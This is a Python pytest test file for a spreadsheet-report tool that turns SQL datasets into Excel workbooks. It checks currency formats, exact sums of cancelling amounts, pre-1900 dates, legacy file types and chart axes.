@pytest.mark.parametrize("sql,money", [
    ("SELECT * FROM stueck", False), ("SELECT * FROM geld", True), ("SELECT * FROM zwischen", True),
    ('SELECT ort, bestand AS bestand FROM "STUECK" WHERE ort IN (SELECT ort FROM nur_stueck)', False)])
def test_amounts_only_from_the_sources_of_the_dataset(files, structure_only, sql, money):
    """5 pieces appeared as 5.00 € because another source has amounts in a column of the same name."""
    wb, result = files(STOCK, f"""datasets:
  zwischen: SELECT * FROM geld
  nur_stueck: SELECT * FROM stueck
  d: '{sql}'
sheets: [{{name: A, rows: [[kpi: {{label: K, data: d, column: bestand}}]]}}]
""")
    assert ("€" in wb["A"]["A5"].number_format, "€" in wb["Daten d"]["B2"].number_format) == (money, money)
    assert not any("Bestand" in n for n in result["notes"])


@pytest.mark.parametrize("sql,mixed", [
    ("SELECT * FROM geld UNION ALL SELECT * FROM stueck", True),
    ("SELECT ort, sum(bestand) AS bestand FROM (FROM geld UNION ALL FROM stueck) GROUP BY ort", True),
    ("SELECT s.ort, s.bestand FROM geld g JOIN stueck s USING (ort)", True),
    ("SELECT g.ort, g.bestand FROM geld g JOIN stueck s USING (ort)", False),
    ("SELECT * FROM geld WHERE ort IN (SELECT ort FROM stueck)", False),
    ("SELECT g.ort, g.bestand FROM geld g JOIN stueck s USING (ort) WHERE s.bestand > 0", False),
    ("SELECT ort, CAST(coalesce(CAST(bestand AS VARCHAR), $$-$$) AS DOUBLE) AS bestand FROM (FROM geld UNION ALL FROM stueck)", True)])
def test_amounts_mixed_with_counts_are_reported(files, structure_only, sql, mixed):
    wb, result = files(STOCK, f"datasets: {{d: '{sql}'}}")
    assert "€" in wb["Daten d"]["B2"].number_format and wb["Daten d"]["B2"].value
    assert any("Source 'stueck': 'Bestand'" in n and "'d'" in n for n in result["notes"]) is mixed


def test_many_columns_mixed_take_no_time(files, structure_only):
    """Every column was tried out on its own: 6 seconds for 400."""
    rows = [["Ort", *(f"Lager {i}" for i in range(400))], ["Nord", *[5] * 400]]
    names = ", ".join(f"lager_{i}" for i in range(400))
    amounts = [rows[0], [None, *["5,00 €"] * 400]]
    start = time.thread_time()
    _, result = files({"geld": (amounts, "General"), "stueck": (rows, "0")},
                      f"datasets: {{d: 'SELECT {names} FROM geld UNION ALL SELECT {names} FROM stueck'}}")
    assert time.thread_time() - start < 3 and sum("shows 'lager_" in n for n in result["notes"]) == 400


@pytest.mark.parametrize("values,decimals", [
    ([0.1, 0.4, 0.9], True), ([100.1, 100.4, 100.9], True), ([0.5, 9.5], True), ([1.5, 200.25], False), ([-20.5, 1.5], False),
    ([5000.5], False), ([50.5, 50.5], False), ([0.5], True)])
@pytest.mark.parametrize("number_format,unit", [("General", ""), ('#,##0.00 "€"', "€")])
def test_axis_keeps_decimals_where_they_matter(files, tmp_path, structure_only, values, decimals, number_format, unit):
    """The line at 0.5 was called 1."""
    rows = [["Ort", "Anzahl", "Wertung"], *([f"O{i}", 1000 * (i + 1), v] for i, v in enumerate(values))]
    files({"a": (rows, number_format)}, """datasets: {d: FROM a}
sheets:
  - name: A
    rows:
      - - table: {id: t, by: ort, values: [{label: W, data: d, column: wertung}, {label: N, data: d, column: anzahl}]}
        - chart: {table: t, type: column, values: [W]}
        - chart: {table: t, type: combo, values: [N], line: W}
        - chart: {table: t, type: column, values: [W, N]}
""")
    with zipfile.ZipFile(tmp_path / "Ausgabe" / "t.xlsx") as z:
        axes = [re.findall(r'<c:valAx>.*?formatCode="([^"]*)"', z.read(f"xl/charts/chart{i}.xml").decode()) for i in (1, 2, 3)]
    single, (_, line), (both,) = axes[0][0], axes[1], axes[2]
    assert single == line and (".00" in single, ".00" in both, "€" in single) == (decimals, False, bool(unit))


@pytest.fixture(scope="module")
def old_types(tmp_path_factory):
    """The same workbook with an error cell as .xls and .ods."""
    folder = tmp_path_factory.mktemp("old")
    workbook(["Ort", "Umsatz"], ["Nord", 10], ["Süd", "=1/0"], ["West", 5]).save(folder / "a.xlsx")
    for suffix in ("xls", "ods"):
        with validate.converted(folder / "a.xlsx", suffix) as path:
            shutil.copyfile(path, folder / f"a.{suffix}")
    return folder


@needs_lo
@pytest.mark.parametrize("suffix,error_note", [("xls", reader.XLS_NOTE), ("ods", "error cells (like")])
def test_what_old_file_types_do_not_tell(old_types, tmp_path, monkeypatch, structure_only, suffix, error_note):
    """The sum is too small because of the error cell; and nobody knows the currency."""
    monkeypatch.setattr(server, "CATALOG", Catalog())
    access.add_root(tmp_path)
    path = shutil.copyfile(old_types / f"a.{suffix}", tmp_path / f"a.{suffix}")
    text = f"title: T\nsources: {{s: {{path: {path}}}}}\ndatasets: {{d: {{sql: FROM s, total: true}}}}"
    notes = build_text(text, tmp_path)["notes"]
    wb = load_workbook(tmp_path / "Ausgabe" / "t.xlsx", data_only=True)
    assert [row[1].value for row in wb["Daten d"]] == ["umsatz", 10, None, 5, 15]
    assert any(error_note in n for n in notes) and any(f"cannot be read from .{suffix} files – the report shows EUR" in n for n in notes)
    assert any(row[0].value == f"a.{suffix}" and "Fehlerzellen" in row[1].value for row in wb["Hinweise"].iter_rows(min_row=5))
    assert any(error_note in n for n in server.open_sources(paths=[str(path)])["tables"][0]["notes"])
    assert not any("cannot be read from" in n for n in build_text(f"currency: EUR\n{text}", tmp_path)["notes"])


@pytest.fixture
def granted(tmp_path):
    access.add_root(tmp_path)  # in the HOME of the test
    return tmp_path


def _made(granted, rows, sql: str, blocks: str = "", locale: str = "de", total: bool = False):
    """Report from the rows of a small workbook; blocks: the first sheet. Returns (path, spec, result)."""
    workbook(*rows).save(granted / "a.xlsx")
    text = (f"title: x\nlocale: {locale}\nsources: {{s: {{path: {granted / 'a.xlsx'}}}}}\n"
            f"datasets: {{d: {{sql: '{sql}', total: {str(total).lower()}}}}}\n"
            + (f"sheets: [{{name: A, rows: [[{blocks}]]}}]\n" if blocks else ""))
    parsed, target = spec.parse_spec(text), access.output(str(granted / "Ausgabe" / "r.xlsx"))
    return target, parsed, report.build(parsed, target, text)


def _journal(seed: int, top: int) -> list[float]:
    """Postings and their counter-entries: 0 in total."""
    chance = random.Random(seed)
    amounts = [round(chance.uniform(0, top), 2) for _ in range(5000)]
    amounts += [-a for a in amounts]
    chance.shuffle(amounts)
    return amounts


@needs_lo
@pytest.mark.parametrize("seed,top", [(0, 50_000), (1, 50_000), (2, 10_000_000)])
def test_sums_that_cancel_out(granted, seed, top):
    """sum() in SQL was off by 1e-8, the formula is exact: a correct report was refused."""
    amounts = _journal(seed, top)
    rows = [["Konto", "Soll", "Haben", "Saldo"], *(["K", max(a, 0), max(-a, 0), a] for a in amounts)]
    values = ("{label: Soll, data: d, column: soll}, {label: Haben, data: d, column: haben}, {label: Saldo, data: d, column: saldo}, "
              "{label: Mittel, data: d, column: saldo, agg: avg}, {label: Diff, expr: \"[Soll] - [Haben]\"}")
    path, _, result = _made(granted, rows, "FROM s", "{kpi: {label: Saldo, data: d, column: saldo}}, "
                            f"{{table: {{by: konto, total: true, values: [{values}]}}}}", total=True)
    assert result["check"]["ok"]
    ws = load_workbook(path, data_only=True)["A"]
    assert ws["A5"].value == 0 and [c.value for c in ws[5]][-3:] == [0, 0, 0]


@needs_lo
@pytest.mark.parametrize("sql", ["SELECT konto, betrag - avg(betrag) OVER () AS rest FROM s",
                                 "SELECT konto, betrag / 3 AS rest FROM s UNION ALL SELECT konto, -betrag / 6 FROM s "
                                 "UNION ALL SELECT konto, -betrag / 6 FROM s"])
def test_sums_of_computed_values_that_cancel_out(granted, sql):
    """A cell holds fewer digits than SQL: what is left of the sum differs, the larger the amounts, the more."""
    chance = random.Random(1)
    rows = [["Konto", "Betrag"], *([f"K{i % 3}", round(chance.uniform(0, 1e8), 2)] for i in range(1500))]
    values = ("{label: Rest, data: d, column: rest}, {label: Mittel, data: d, column: rest, agg: avg}, "
              "{label: Diff, expr: \"[Rest] - [Mittel]\"}, {label: Mal, expr: \"([Rest] + 1) * 5 / 2\"}")
    *_, result = _made(granted, rows, sql, "{kpi: {label: Rest, data: d, column: rest}}, "
                       f"{{table: {{by: konto, total: true, values: [{values}]}}}}", total=True)
    assert result["check"]["ok"]


@needs_lo
def test_accounts_that_cancel_out_as_divisor(granted):
    """1200.5 + 349.9 - 1550.4 is 2e-13 in binary, but 0 for LibreOffice: divided by it, one side was empty, the other huge."""
    chance, rows = random.Random(3), [["Konto", "Um", "Sa"], ["A", 1, 1200.5], ["A", 2, 349.9], ["A", 3, -1550.4]]
    for i in range(60):
        part = [round(chance.uniform(-5000, 5000), 2) for _ in range(5)]
        rows += [[f"K{i}x", 100, v] for v in (*part, round(-sum(part), 2))]
    path, *_ = _made(granted, rows, "FROM s", "{table: {by: konto, values: [{label: Um, data: d, column: um}, "
                     "{label: Sa, data: d, column: sa}, {label: Q, expr: \"[Um] / [Sa]\"}]}}")
    rows = load_workbook(path, data_only=True)["A"].iter_rows(min_row=5, values_only=True)
    assert {(row[2], row[3] or None) for row in rows} == {(0, None)}
    formula = load_workbook(path)["A"]["D5"].value  # Excel leaves the 2e-13 in the sum
    assert re.fullmatch(r'=IFERROR\(B5/ROUND\(C5,\d+\),""\)', formula)


@needs_lo
def test_divisor_inside_a_divisor_that_is_0(granted):
    rows = [["Konto", "Kosten", "Umsatz", "Kurs", "EUR"], ["A", 100, 1e6, 1 / 0.92, 1e6 / (1 / 0.92)], ["B", 100, 1e6, 1 / 0.92, 9e5]]
    columns = ", ".join(f"{{label: {c}, data: d, column: {c.lower()}, format: number}}" for c in rows[0][1:])
    path, *_ = _made(granted, rows, "FROM s", f"{{table: {{by: konto, values: [{columns}, "
                     "{label: Q, expr: \"[Kosten] / ([Umsatz] / [Kurs] - [EUR])\"}]}}")
    ws = load_workbook(path, data_only=True)["A"]
    assert not ws["F5"].value and ws["F6"].value == pytest.approx(0.005)


@needs_lo
def test_quotient_of_rounding_errors_is_refused(granted):
    chance = random.Random(1)
    rows = [["Konto", "Um", "Sa"], *(["A", 100, round(chance.uniform(0, 1e6), 2)] for _ in range(40))]
    with pytest.raises(ToolError, match="A!D5"):
        _made(granted, rows, "SELECT konto, um, sa - avg(sa) OVER () AS sa FROM s", "{table: {by: konto, values: ["
              "{label: Um, data: d, column: um}, {label: Sa, data: d, column: sa}, {label: Q, expr: \"[Um] / [Sa]\"}]}}")


def test_total_row_adds_exactly(granted, monkeypatch):
    """Before Python 3.12, sum() of floats lost the 1.5."""
    def plain(values, start=0):
        for v in values:
            start = start + v
        return start
    monkeypatch.setattr("excel_mcp.writer.sum", plain, raising=False)
    path, *_ = _made(granted, [["Konto", "Betrag"], ["a", 1e16], ["b", 1.5], ["c", -1e16]], "FROM s",
                     "{table: {by: konto, total: true, values: [{label: Summe, data: d, column: betrag}]}}")
    assert load_workbook(path, data_only=True)["A"]["B8"].value == 1.5


@needs_lo
@pytest.mark.parametrize("day", [date(1900, 1, 1), date(1900, 2, 27), date(1900, 2, 28), date(1900, 3, 1)])
def test_first_days_of_1900(granted, day):
    """Excel counts a 29.02.1900: a placeholder date made the report count as outdated right away."""
    path, parsed, result = _made(granted, [["Name", "Datum"], ["A", day], ["B", date(2026, 5, 1)]], "FROM s",
                                 "{kpi: {label: Erstes, data: d, column: datum, agg: min}}, {table: {by: datum, values: "
                                 "[{label: Anzahl, data: d, agg: count}, {label: Letztes, data: d, column: datum, agg: max}]}}")
    wb = load_workbook(path, data_only=True)
    assert wb["A"]["A5"].value.date() == day and report.check(parsed, path, [])["ok"]
    assert report.export_pdf(parsed, path, []).exists()
    early = day < date(1900, 3, 1)
    assert sum("one day too early" in note for note in result["notes"]) == early
    assert ("Hinweise" in wb.sheetnames) == early
    assert not early or "einen Tag zu früh" in wb["Hinweise"]["B5"].value


@needs_lo
@pytest.mark.parametrize("locale,shown,note", [("de", "02.03.1850", "Daten vor 1900 stehen als Text"),
                                               ("en", "1850-03-02", "dates before 1900 are text")])
def test_dates_before_1900(granted, locale, shown, note):
    """One date of birth stopped the whole report without naming the column."""
    rows = [["Name", "Geboren"], ["A", "02.03.1850"], ["B", "31.12.1899"], ["C", "02.05.1990"]]
    path, parsed, result = _made(granted, rows, "FROM s", "{kpi: {label: Anzahl, data: d, agg: count}}", locale)
    wb = load_workbook(path, data_only=True)
    column = [row[1].value for row in wb.worksheets[1].iter_rows(min_row=2)]
    assert column[0] == shown and isinstance(column[1], str) and column[2] == datetime(1990, 5, 2)
    assert "'geboren'" in wb.worksheets[2]["B5"].value and note in wb.worksheets[2]["B5"].value
    assert any("before 1900" in n and "2 cells" in n for n in result["notes"]) and report.check(parsed, path, [])["ok"]


@pytest.mark.parametrize("block", [
    "{kpi: {label: x, data: d, column: geboren, agg: min}}", "{kpi: {label: x, data: d, column: geboren, agg: max}}",
    "{table: {by: geboren, values: [{label: n, data: d, agg: count}]}}",
    "{table: {by: name, values: [{label: n, data: d, column: geboren, agg: max}]}}"])
def test_no_calculation_with_dates_before_1900(granted, block):
    with pytest.raises(ToolError, match="Column 'geboren' in 'd' contains dates before 1900"):
        _made(granted, [["Name", "Geboren"], ["A", "01.01.1850"], ["B", "02.05.1990"]], "FROM s", block)


def test_many_columns_with_dates_before_1900_take_no_time(granted):
    """One pass over the rows, not one per column."""
    catalog = Catalog()
    columns = ", ".join(f"DATE '1850-01-01' + CAST(i AS INTEGER) AS c{n}" for n in range(1000))
    parsed = spec.parse_spec(f"title: x\nsources: {{s: {{path: {granted / 'a.xlsx'}}}}}\n"
                             f"datasets: {{d: \"SELECT 1 AS a\"}}")
    catalog.define("d", f"SELECT {columns} FROM range(1000) t(i)")
    start = time.thread_time()
    writer = Writer(parsed, catalog, {"d": set()}, {"d": set()})
    assert len(writer.early) == 1000 and writer.rows["d"][1][999] == "02.01.1850"
    assert time.thread_time() - start < 5


@needs_lo
def test_first_day_of_1900_as_text(granted):
    """Read as a timestamp, it was stored as day 0."""
    rows = [["Name", "Datum"], ["A", "01.01.1900"], ["B", "02.05.1990"]]
    path, parsed, _ = _made(granted, rows, "SELECT name, datum::TIMESTAMP AS datum FROM s",
                            "{kpi: {label: Erstes, data: d, column: datum, agg: min}}")
    wb = load_workbook(path, data_only=True)
    assert wb["A"]["A5"].value == wb.worksheets[1]["B2"].value == datetime(1900, 1, 1) and report.check(parsed, path, [])["ok"]


def test_infinite_date_is_refused(granted):
    """Python gets it as 01.01.0001 – a date that some programs really write for "none"."""
    count = "{kpi: {label: Anzahl, data: d, agg: count}}"
    with pytest.raises(ToolError, match="'wann' in 'd' contains infinity"):
        _made(granted, [["n"], [1]], "SELECT ''-infinity''::DATE AS wann FROM s", count)
    path, *_ = _made(granted, [["n"], [1]], "SELECT DATE ''0001-01-01'' AS wann FROM s", count)
    assert load_workbook(path).worksheets[1]["A2"].value == "01.01.0001"


@needs_lo
def test_total_beyond_the_largest_float_names_the_cell(granted):
    rows = [["K", "V"], ["a", 1e308], ["a", 1e308], ["b", -1e308], ["b", -1e308]]
    with pytest.raises(ToolError, match="A!B5"):
        _made(granted, rows, "FROM s", "{table: {by: k, total: true, values: [{label: V, data: d, column: v}]}}")
    rows = [["K", "N", "V"], *(["a", 1, v] for v in (1e308, -1e308, 1e308, -1e308))]
    path, *_ = _made(granted, rows, "FROM s", "{table: {by: k, values: [{label: N, data: d, column: n}, {label: V, data: d, column: v}, "
                     "{label: Q, expr: \"[N] / [V]\"}]}}")
    assert not load_workbook(path, data_only=True)["A"]["D5"].value


def test_dates_python_does_not_know(granted):
    """DuckDB returns them as text."""
    sql = "SELECT DATE ''10000-01-01'' AS a, DATE ''0044-03-15 (BC)'' AS b, DATE ''0850-03-02'' AS c FROM s"
    path, *_ = _made(granted, [["n"], [1]], sql, "{kpi: {label: Anzahl, data: d, agg: count}}")
    assert [c.value for c in load_workbook(path).worksheets[1][2]] == ["10000-01-01", "0044-03-15 (BC)", "02.03.0850"]


def test_times_before_1900(granted):
    sql = "SELECT TIMESTAMP ''1850-03-02 14:05:00'' AS wann, TIMESTAMP ''1850-03-02 14:05:33'' AS genau FROM s"
    path, *_ = _made(granted, [["n"], [1]], sql, "{kpi: {label: Anzahl, data: d, agg: count}}")
    assert [c.value for c in load_workbook(path).worksheets[1][2]] == ["02.03.1850 14:05", "02.03.1850 14:05:33"]


def test_combo_without_values_draws_the_line_once(built, samples, tmp_path, structure_only):
    built()
    build_text(small(samples, """      - - table: {id: t, by: region, values: [{label: Umsatz, data: ist, column: umsatz_netto},
            {label: Aufträge, data: ist, agg: count}]}
        - chart: {table: t, type: combo, line: Aufträge}"""), tmp_path)
    with zipfile.ZipFile(tmp_path / "Ausgabe" / "t.xlsx") as z:
        chart = z.read("xl/charts/chart1.xml").decode()
    assert chart.count("<c:ser>") == 2 and "Umsatz, Aufträge nach Region" in chart


def test_names_are_sorted_as_people_do(built, samples, tmp_path, structure_only):
    built()
    build_text(small(samples, "      - - table: {by: land, values: [{label: W, data: ist, agg: count}]}",
                     "  ist: SELECT unnest(['Zypern', 'aachen', 'Österreich', 'Oslo', 'Belgien', 'Ägypten', 'Øresund']) AS land"), tmp_path)
    ws = load_workbook(tmp_path / "Ausgabe" / "t.xlsx")["Übersicht"]
    names = [cell.value for cell in ws["A"]]
    start = names.index("Land") + 1
    assert names[start:start + 7] == ["aachen", "Ägypten", "Belgien", "Øresund", "Oslo", "Österreich", "Zypern"]


@pytest.mark.parametrize("name,header", [("PLZ", "PLZ"), ("Kunden Nr.", "Kunden Nr."), ("Land_Code", "Land_Code"),
                                         ("land_code", "Land code")])
def test_header_of_the_categories_keeps_its_name(built, samples, tmp_path, name, header, structure_only):
    built()
    build_text(small(samples, f"      - - table: {{by: {name}, values: [{{label: W, data: ist, agg: count}}]}}",
                     f'  ist: SELECT region AS "{name}" FROM crm'), tmp_path)
    ws = load_workbook(tmp_path / "Ausgabe" / "t.xlsx")["Übersicht"]
    assert header in [cell.value for cell in ws["A"]]
